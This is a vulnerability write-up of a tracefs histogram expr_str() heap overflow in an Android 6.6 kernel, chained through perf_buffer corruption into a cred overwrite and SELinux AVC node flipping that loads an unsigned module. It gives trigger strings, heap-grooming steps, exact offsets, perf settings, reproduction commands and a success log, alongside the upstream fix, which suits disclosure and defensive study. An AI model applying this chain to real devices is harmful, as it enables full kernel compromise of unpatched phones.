# WRITEUP — tracefs histogram `expr_str()` heap overflow → cred → module load

**Target**: HONOR WIN RT (AAK-AN00), Android 17, kernel
`6.6.118-android15-8-g554929766a0d-abogki544555896-4k` (arm64, 4K pages, GKI)
**Start**: shell context, `uid 2000`, `u:r:shell:s0` (adb shell / Shizuku)
**SELinux**: `Enforcing=1` throughout
**End**: `finit_module() == 0` (arbitrary kernel module load), `enforce=1`
**CVE**: none assigned (verified 2026-12-29 — see §8)
**Upstream fix**: `935601a4276f28105498609f7f98aa66e86e9c96` (mainline v7.3),
`a9522d5d5d21acef8a2453a4f05012802f188d62` (6.6.y v6.6.163)

---

## 1. Root cause

### 1.1 The bug

`kernel/trace/trace_events_hist.c` in 6.6.118 (pre-`seq_buf`):

```c
static void expr_field_str(struct hist_field *field, char *expr)
{
	if (field->flags & HIST_FIELD_FL_VAR_REF)
		strcat(expr, "$");
	else if (field->flags & HIST_FIELD_FL_CONST) {
		char str[HIST_CONST_DIGITS_MAX];

		snprintf(str, HIST_CONST_DIGITS_MAX, "%llu", field->constant);
		strcat(expr, str);
	}

	strcat(expr, hist_field_name(field, 0));
	...
}

static char *expr_str(struct hist_field *field, unsigned int level)
{
	char *expr;

	if (level > 1)
		return NULL;

	expr = kzalloc(MAX_FILTER_STR_VAL, GFP_KERNEL);   /* 256 bytes */
	if (!expr)
		return NULL;
	...
	expr_field_str(field->operands[0], expr);
	...
	expr_field_str(field->operands[1], expr);
	return expr;
}
```

`expr_field_str()` is a separate function that receives `char *expr` with no
object-size information. With `CONFIG_FORTIFY_SOURCE`, `strcat(expr, src)`
compiles to `strlcat(expr, src, SIZE_MAX)` (the `__builtin_object_size()` of a
function parameter is unknown), so the compile-time bound check never fires —
the only runtime check is `result == SIZE_MAX`, which is never true here. The
overflow is a plain, linear, attacker-controlled heap overflow of a
`kmalloc-256` object.

The source of the oversized string is `hist_field_name(field, 0)`: for a
`HIST_FIELD_FL_VAR_REF` field without `system`, it returns `field->name`. A
variable reference is created by `create_var_ref()` / `init_var_ref()`, which
does `ref_field->name = kstrdup(var_field->var.name)`. The variable name comes
from the trigger string and has **no length limit** (only the 4096-byte trigger
write limit).

### 1.2 Two-step trigger

Histogram triggers are written to
`/sys/kernel/tracing/events/kmem/rss_stat/trigger` (mode `0666`, writable from
the shell domain). The trigger string is parsed by `event_hist_trigger_parse()`.

**T1** — register a histogram variable with a long name:

```
hist:keys=common_pid:<NAME>=size
```

`<NAME>` is a 278-byte variable name (arbitrary bytes except a small forbidden
set: `\0 : , = + - * / ( ) .` and the substring `" if "`). The value expression
`size` is a non-constant event field, so `parse_expr()` builds an EXPR|VAR field
with `var.name = kstrdup(NAME)`. When the trigger is registered,
`save_hist_vars()` links its `hist_data` into `tr->hist_vars`.

**T2** — reference that variable from a second trigger:

```
hist:keys=common_pid:<var>=3+$<NAME>
```

Parsing `$<NAME>` calls `find_var_file()` → finds T1's variable →
`create_var_ref()` → `ref_field->name = kstrdup(NAME)`, flags
`HIST_FIELD_FL_VAR_REF`. Then `expr_str()` renders the expression `3+$NAME`:

1. `expr_field_str(CONST 3, expr)` → `"3"`
2. operator `+` → `"+"`
3. `expr_field_str(VAR_REF, expr)` → `"$"` + `strcat(expr, NAME)`

The string written is `"3+$" + NAME`, length 3 + 278 = 281 bytes plus NUL.
The buffer is 256 bytes → **26-byte overflow** at offsets 256…281:

```
S[256..280] = NAME[253..277]      (25 bytes)
S[281]      = '\0'
```

### 1.3 Overflow bytes

Choosing the `NAME` layout:

```
NAME[0..252]   = 'A' * 253
NAME[253..256] = 0x01 * 4
NAME[257..276] = 'A' * 20
NAME[277]      = 0x33
```

the overflow into the adjacent `kmalloc-256` object `M` is:

| offset | value | meaning |
|---|---|---|
| M[0..3] | `01 01 01 01` | `perf_buffer.refcount = 0x01010101` |
| M[4..23] | `'A' * 20` | rcu_head / padding |
| M[24] | `0x33` | `nr_pages` low byte = 51 |
| M[25] | `0x00` | `nr_pages` high byte |
| M[26..27] | untouched (0) | `nr_pages = 51` |

`refcount = 0x01010101` matters: on process exit `ring_buffer_put()` would
otherwise free the buffer using the corrupted `nr_pages = 51`, walking 51
bogus `data_pages[]` entries. A huge refcount prevents the free (the object is
leaked instead).

---

## 2. From overflow to arbitrary write: `perf_buffer` + `PERF_SAMPLE_REGS_USER`

### 2.1 `perf_buffer` layout (BTF, size 240)

`perf_mmap()` → `rb_alloc(1, ...)` does `kzalloc_node(sizeof(*rb) + nr_pages *
sizeof(void *))` = `kzalloc_node(248)` → `kmalloc-256`. Fields:

| offset | field |
|---|---|
| 0x00 | `refcount` (atomic) |
| 0x08 | `rcu_head` (16 B) |
| 0x18 | `nr_pages` (int) |
| 0x1c | `overwrite` (int) |
| 0x20 | `paused` |
| 0x28 | `head` |
| 0xE8 | `user_page` |
| 0xF0 | `data_pages[]` (flexible array; `data_pages[0]` @ 240, `[1]` @ 248, `[2]` @ 256) |

`data_pages[2]` lies **beyond the 256-byte slot**, i.e. at the first 8 bytes of
the *next* `kmalloc-256` object. If that object is the `kstrdup` of the
synthetic-event command (`last_cmd`, 256 bytes), its first 8 bytes are the
first 8 bytes of our synthetic-events write payload — a fully controlled value
`V`.

### 2.2 Sample write math

When the ring buffer writes a sample of size `S` at byte offset `off`:

```c
page = (offset >> 12) & (nr_pages - 1);
off  = offset & 0xfff;
addr = data_pages[page] + off;
```

With `nr_pages = 51`, `mask = 50 = 0b110010`:

- offsets < 0x2000: `(offset >> 12) ∈ {0,1}` → `& 50 == 0` → page 0 (real page)
- first offset ≥ 0x2000: `(offset >> 12) == 2` → `2 & 50 == 2` → page 2 →
  `data_pages[2] = V` → **write at `V + (offset & 0xfff)`**
- page 1 (`data_pages[1]`, uninitialized) is never selected because bit 0 of
  the mask is 0.

Sample record layout for `PERF_SAMPLE_REGS_USER` (user registers only, no
stack/IP):

```
[0..7]   perf_event_header { u32 type=9; u16 misc=2; u16 size }
[8..15]  abi = 2 (PERF_SAMPLE_REGS_ABI_64)
[16..]   X0, X1, ... for each bit set in sample_regs_user
```

- **136-byte sample** (`sample_regs_user = 0x7fff`, X0..X14):
  sample *j* is at offset `136*j`. `j = 61` → offset `0x2068` → page 2,
  off `0x68` → write at `V + 0x68`. Choose `V = cred - 0x68` → writes at `cred`.
- **24-byte sample** (`sample_regs_user = 0x1`, X0 only):
  sample *j* is at offset `24*j`. `j = 342` → offset `0x2010` → page 2,
  off `0x10` → write at `V + 0x10`. Choose `V = node - 4` → writes at
  `node + 12`.

The perf event is created with:

```c
attr.type = PERF_TYPE_SOFTWARE;
attr.config = PERF_COUNT_SW_PAGE_FAULTS;
attr.sample_period = 1;
attr.sample_type = PERF_SAMPLE_REGS_USER;
attr.sample_regs_user = mask;
attr.disabled = 1;
attr.exclude_kernel = 1;
attr.exclude_hv = 1;
perf_event_open(&attr, 0, -1, -1, 0);
```

After `PERF_EVENT_IOC_ENABLE`, a small asm loop (`fault_loop_asm`) loads
X0..X16 from a struct and executes `str xzr, [x15]` on a `PROT_NONE` page,
`x16` times. Each fault produces one sample with the loaded registers.

### 2.3 kmalloc-256 grooming (the 6-step)

To place the perf_buffer, the `expr_str()` buffer and the synth `last_cmd` into
three adjacent `kmalloc-256` slots, the PoC uses:

- **inotify** `fsnotify_group`: `inotify_init1()` allocates `kzalloc(216)` →
  `kmalloc-256`; `close()` frees it synchronously via `fsnotify_put_group()`
  (in `__fput` task_work).
- **timerfd** burner: `timerfd_ctx` is `kzalloc(224)` → `kmalloc-256`, with no
  per-user instance cap (inotify instances are capped at 128 per
  `(user_ns, euid)`), used to defragment partial slabs until 16 consecutive
  timerfds share one slab.

Find three consecutive inotify slots `i-1, i, i+1` in one slab via the kmem
tracepoint pointers, then run the 6-step (no other syscalls in between):

1. `close(i+1)` — frees slot `i+1`
2. `write(synthetic_events, payload255)` — `last_cmd_set()` does
   `kstrdup(256)` which takes slot `i+1` (first 8 bytes = `V`);
   `check_command()` then allocates a second 256 object, `argv_split()`
   allocates kmalloc-192 + kmalloc-32, `kfree(saved_cmd)` returns the second
   slot, and the parse fails with `-EINVAL` (expected)
3. `close(i)` — frees slot `i`
4. `mmap(perf_fd, 8192)` — `perf_mmap()` → `rb_alloc()` → `kzalloc_node(248)`
   takes slot `i` = **perf_buffer M**
5. `close(i-1)` — frees slot `i-1`
6. `write(trigger, T2)` — `expr_str()`'s `kzalloc(256)` takes slot `i-1` and
   the 26-byte overflow lands in `M`; now `M.nr_pages = 51` and
   `data_pages[2] = V`

The payload `V` is parsed as a synthetic-event command line first
(`trace_parse_run_command`), so its 8 bytes must not contain `0x00`, `0x0a`,
`0x23`, and should avoid whitespace (the PoC accepts at most one non-leading
whitespace byte, which still takes the same `-EINVAL` path).

---

## 3. Round 1 — overwriting the current `cred`

### 3.1 Leaking `cred` and `task_security_struct`

The kmem tracepoints are enabled from the rss_stat trigger file:

```
enable_event:kmem:kmalloc
enable_event:kmem:kmem_cache_alloc
```

and read from `/sys/kernel/tracing/per_cpu/cpu0/trace_pipe_raw`. The raw
records contain the `call_site` (full kernel text pointer; its low 21 bits are
KASLR-invariant), `ptr`, `bytes_req`, `bytes_alloc`.

`prctl(PR_CAP_AMBIENT_CLEAR_ALL, ...)` (47, 4, 0, 0, 0) calls
`prepare_creds()` → `kmem_cache_alloc(cred_jar, GFP_KERNEL)` with
`bytes_req = 184` and `call_site & 0x1fffff == 0x38458` (return address of
`bl kmem_cache_alloc` at `prepare_creds+0x1c`). The next `kmalloc(24)` record
is the new `task_security_struct`. Both pointers are used directly — no
`/proc/kallsyms` or dmesg access is needed (`kptr_restrict=2`,
`dmesg_restrict=1` do not matter).

`cred` layout on this build (BTF, size 184):

| offset | field |
|---|---|
| 0x00 | `usage` |
| 0x08 | `uid`, `gid` |
| 0x10 | `suid`, `sgid` |
| 0x18 | `euid`, `egid` |
| 0x20 | `fsuid`, `fsgid` |
| 0x28 | `securebits` |
| 0x30 | `cap_inheritable` |
| 0x38 | `cap_permitted` |
| 0x40 | `cap_effective` |
| 0x48 | `cap_bset` |
| 0x50 | `cap_ambient` |
| 0x58..0x7f | keyrings |
| 0x80 | `security` (task_security_struct *) |

### 3.2 The write

`V = cred - 0x68` (checked for forbidden bytes in the synth parser; retried on
the next `prctl` allocation if a byte is forbidden). A 136-byte-sample perf
event is pre-opened **before** the cred is patched (after the cred is patched,
`perf_event_open()` itself would perform `capable()` checks and create extra
SELinux nodes that confuse the later leak).

62 faults (`j = 0..61`) with:

- `X5 = X6 = X7 = 0x1FFFFFFFFFF` (cap_permitted, cap_effective, cap_bset)
- `X14 = tsec_addr` (keeps the real `cred->security`, so the SID stays shell)
- everything else 0

Sample 61 lands at `cred` and writes `cred+0..135`:

- `usage = 0x0018000200000009` (the 8-byte perf header — huge, prevents free)
- `uid = 2`, `gid = 0` (from `abi = 2` at cred+8)
- `suid/sgid/euid/egid/fsuid/fsgid = 0`
- `securebits = 0`, `cap_inheritable = 0`, `cap_ambient = 0`
- `cap_permitted = cap_effective = cap_bset = 0x1FFFFFFFFFF`
- `security = tsec_addr` (unchanged SID)

Result: `geteuid() == 0`, full capabilities, but the process is still
`u:r:shell:s0` and SELinux is still `Enforcing=1`.

---

## 4. Rounds 2–3 — flipping SELinux AVC nodes to load a module under Enforcing=1

With `euid=0` and full caps, call `finit_module(fd, "", 0)` on an unsigned test
module file in `/data/local/tmp` (`shell_data_file`). Two SELinux checks occur:

1. **`capable(CAP_SYS_MODULE)`** → `selinux_capable()` →
   `avc_has_perm(shell_sid, shell_sid, SECCLASS_CAPABILITY=5, 1<<16)`:
   denied. The AVC miss path allocates an `avc_node` (`kmem_cache_alloc`,
   `bytes_req = 72`, `call_site & 0x1fffff == 0x8800c`) → the syscall returns
   `-EPERM`. The trace record gives **node A**.
2. **`selinux_kernel_module_from_file()`** →
   `avc_has_perm(shell_sid, shell_data_file_sid, SECCLASS_SYSTEM=4, 0x20)`
   (module_load): denied → **node B** (`0x8800c`) → `-EACCES`.

`avc_node` layout (BTF, size 72):

```
0x00 ae: { ssid@0, tsid@4, tclass@8,
           avd@12: { allowed@12, auditallow@16, auditdeny@20,
                     seqno@24, flags@28 },
           xp_node@32 }
0x28 list (hlist_node, 16 B)
0x38 rhead (rcu_head, 16 B)
```

**Flip a node**: run another 6-step round with a fresh NAME/var and a 24-byte
sample perf event; `V2 = node - 4`; 343 faults with `X0 = 1`. Sample 342 lands
at `node + 12` and writes 24 bytes:

| bytes | field | value |
|---|---|---|
| 0..3 | `allowed` | `0x00000009` |
| 4..7 | `auditallow` | `0x00180002` |
| 8..11 | `auditdeny` | `2` |
| 12..15 | `seqno` | `0` |
| 16..19 | `flags` | `1` (`AVD_FLAGS_PERMISSIVE`) |
| 20..23 | `xp_node` low 32 | `0` (xp_node was NULL) |

On the next `finit_module()`:

- The capability check hits node A (`allowed=9`, `denied=0x10000`).
  `avc_denied()` sees `flags & AVD_FLAGS_PERMISSIVE` while enforcing=1 and
  calls `avc_update_node(GRANT, 0x10000, seqno=0)`: a replacement node is
  allocated (`call_site & 0x1fffff == 0x8863c`), gets `allowed |= 0x10000`
  (`0x10009`) with `flags=1`, and `hlist_replace_rcu()` replaces node A. The
  check returns 0.
- The module_load check misses → node B allocated (`0x8800c`) → `-EACCES`.
  Leak node B (the last `0x8800c` record; the `0x8863c` record is the
  replacement of A).
- Flip node B the same way. On the next `finit_module()`:
  - capability check hits the replacement of A (`allowed & 0x10000`) → passes;
  - module_load check hits node B (`allowed=9`, `denied=0x20`) →
    `avc_update_node(GRANT, 0x20)` → `allowed |= 0x20` (`0x29`) → returns 0;
  - **`finit_module() == 0`** — the module is loaded.

The test module `poc/mini.c` only prints `"mini init"` in its init and returns
0. After load: `/proc/modules` contains `mini … Live`, `/sys/fs/selinux/enforce`
is still `1`.

### Reliability notes

- The AVC cache (`AVC_CACHE_SLOTS = 512`, threshold 512, reclaim 16 per alloc)
  can reclaim a patched node at any time (and the process itself allocates
  nodes via `capable()` checks). The PoC uses a small state machine:
  - `finit_module` returns `-EPERM` → node A was reclaimed/missing → re-leak
    node A (new `0x8800c` record) and flip again;
  - returns `-EACCES` → capability passed, node B was reclaimed → re-leak and
    flip B;
  - returns `0` → success.
- Because the AVC cache churns quickly, the chain must not sleep between
  rounds; the whole chain runs in a few seconds.
- Each round closes its inotify fds (`close_round_fds`) to stay under the
  128-instance inotify limit; the timerfd burner has no such limit.
- `perf_event_open()` for the flip rounds is done **before** Round 1 (12 fds
  are pre-opened: one 0x7fff and eleven 0x1), because after the cred is patched
  the `perfmon_capable()` check would allocate additional capability AVC nodes
  that mix with node A/B in the trace.

### The test module

`poc/mini.c` is built for the exact target kernel:

- exact `vermagic` string
- empty `__versions` section with `SHF_ALLOC` (accepted because
  `CONFIG_MODULE_SIG_FORCE` is unset on this build; no `sig_enforce` symbol)
- KCFI type IDs matching the call sites
- `.gnu.linkonce.this_module` sized/laid out as `struct module` (0x600;
  `name@0x18`, `init@0x188`, `exit@0x5b8`)
- imports only `_printk` (an unprotected GKI symbol)

The module is unsigned and loads fine under `Enforcing=1` once the two AVC
nodes are flipped.

---

## 5. Why FORTIFY and other mitigations do not stop it

- **FORTIFY_SOURCE**: `expr_field_str()` is a non-inlined function taking
  `char *expr`; `strcat()` becomes `strlcat(expr, src, SIZE_MAX)`. The
  compile-time object size is unknown, so the fortify `__write_overflow` check
  never fires and the runtime check only panics on `SIZE_MAX`.
- **`kptr_restrict=2` / `dmesg_restrict=1`**: not needed — all kernel pointers
  come from the raw kmem tracepoint records readable from `trace_pipe_raw`.
- **KASLR**: the core chain does not need the KASLR slide. Only the low 21 bits
  of `call_site` are used to recognize allocation sites (`MIN_KIMG_ALIGN = 2 MiB`
  on arm64), and the leaked heap pointers are used as-is.
- **SELinux Enforcing**: the shell domain is allowed to write the tracefs
  trigger files and open perf events; `selinux_state.enforcing` is never
  written. The two capability/module_load checks are passed via the
  permissive-flag `avc_node` technique (prior art used by other KernelSU
  exploits), which only relies on the heap write primitive.

---

## 6. Reproduction

```sh
clang -O2 -o expr_str_poc poc/expr_str_poc.c          # aarch64 Android/bionic
(cd poc && ./build_mini.sh)                           # needs clang + ld.lld

adb push expr_str_poc /data/local/tmp/expr_str_poc
adb push poc/mini.ko /data/local/tmp/x.ko
adb shell
$ cd /data/local/tmp && chmod 755 expr_str_poc && ./expr_str_poc 2>&1 | tee stage8.log
```

The exact run captured in `poc/run-on-honor-winrt.log` shows:

```
faults(62): ENABLE=0/0 euid=0 uid=2
finit_module -> -1 errno=1         (node A = 0xffffff88ff87c120)
finit_module -> -1 errno=13        (node B = 0xffffff88ff87c318)
finit_module -> 0 errno=0          *** SUCCESS ***
/proc/modules len=2047 has_mini=1
enforce=1
```

The PoC's constants (call-site low-21 values, BTF offsets, `perf_buffer` /
`cred` / `avc_node` layouts, sample sizes) target the exact kernel build listed
at the top. Other kernels need their own offsets derived from `vmlinux`/BTF,
but the technique is generic to 6.6.x builds with the pre-`seq_buf`
`expr_str()`.

---

## 7. Fix

Upstream series by Pengpeng Hou (ISCAS), posted to linux-trace-kernel and
mainlined by Steven Rostedt:

- `988995c0552b6213b6bf16cea57258d4842c1488` — *tracing: Use `__free()` for
  `expr_str()` buffer*
- `a5ca27e8ff1c10e949af7cfe474d6d1a08fb5601` — *tracing: Return `ERR_PTR()`
  from `expr_str()`*
- `935601a4276f28105498609f7f98aa66e86e9c96` — *tracing: Bound histogram
  expression strings with seq_buf* (the actual bound)

`expr_field_str()` now takes a `struct seq_buf *` and returns `-E2BIG` if the
rendered name would exceed `MAX_FILTER_STR_VAL`, so the expression string can no
longer overflow the 256-byte buffer.

Release boundary (verified against tags):

| Branch | First release with fix | Previous release |
|---|---|---|
| mainline | **v7.3** (2026-10-18) | v7.2 (2026-08-16) |
| 6.6.y | **v6.6.163** (2026-11-23) | v6.6.162 (2026-11-06) |
| 6.1.y / 6.12.y / 6.18.y | 6.1.193 / 6.12.117 / 6.18.61 | — |

The tested device kernel 6.6.118 (built 2026-08-10) predates all of them.

---

## 8. CVE status verification (2026-12-29)

No CVE ID has been assigned to this fix. Sources checked:

1. **Linux kernel CNA repository**
   (`https://git.kernel.org/pub/scm/linux/security/vulns.git`, HEAD
   `e4c0ecd483e8866ed1f82e9bd7e5e3dc6aeec649`): `cve/published/2026` (63,079
   files), `cve/reserved` (156), `cve/review` (944), `cve/rejected` (2,104),
   `cve/returned` (120) — grep for `935601a4276f`, `a9522d5d5d21`,
   `Bound histogram expression strings`, `expr_field_str`, `a5ca27e8ff1c`,
   `988995c055`, `a0777b9e5315`: **0 hits**. Positive control `CVE-2026-64028`
   found.
2. **NVD API 2.0** keyword searches: `Bound histogram expression strings` (0),
   `expr_field_str` (0), `expr_str` (0), `histogram seq_buf` (0),
   `Return ERR_PTR from expr_str` (0), `Use __free for expr_str` (0).
   `trace_events_hist` returns only CVE-2023-53005 and CVE-2026-64028, both
   different bugs.
3. **cvelistV5 / GitHub Advisory Database** (GitHub code search): no record
   for this fix. `trace_events_hist` hits: CVE-2026-64028, CVE-2026-68283,
   CVE-2026-97934 — all verified different (descriptions below).
4. **OSV** commit query for `935601a4276f…`: `{}` (no record).
5. **Commit messages**: mainline `935601a4276f` and stable `a9522d5d5d21`
   contain no CVE reference (`a9522d5d5d21` only has `Stable-dep-of:
   a0777b9e5315`; that commit is also absent from the CNA repository).

Distinct tracing/histogram CVEs that are **not** this bug:

- **CVE-2026-64028** — *tracing: Avoid NULL return from hist_field_name() on
  truncation* (NULL deref; different fix; introduced later, not present in
  6.6.118)
- **CVE-2026-97922** — *tracing: Free histogram var refs regardless of how
  often they are referenced* (leak)
- **CVE-2026-68283** — *tracing: Fix use-after-free freeing trigger private
  data*
- **CVE-2026-97934** — *tracing: Fix memory corruption from a "STACKTRACE"
  histogram key*

If a CVE is assigned later, this repository will be updated.

---

## 9. Files

| File | Description |
|---|---|
| `poc/expr_str_poc.c` | Full exploit source (the exact build tested on device) |
| `poc/mini.c` | Test module source (printk only) |
| `poc/versions.S`, `poc/sections.S` | Module section stubs (`__versions`, `.plt`, …) |
| `poc/build_mini.sh` | Builds `mini.ko` with clang + ld.lld |
| `poc/run-on-honor-winrt.log` | Device run log (success) |

## 10. References

- Upstream fix (mainline):
  https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=935601a4276f28105498609f7f98aa66e86e9c96
- Stable backport (6.6.y):
  https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/commit/?id=a9522d5d5d21acef8a2453a4f05012802f188d62
- Patch series on patchwork (linux-trace-kernel):
  https://patchwork.kernel.org/project/linux-trace-kernel/list/?q=Bound+histogram+expression+strings
- Linux kernel CNA repository:
  https://git.kernel.org/pub/scm/linux/security/vulns.git
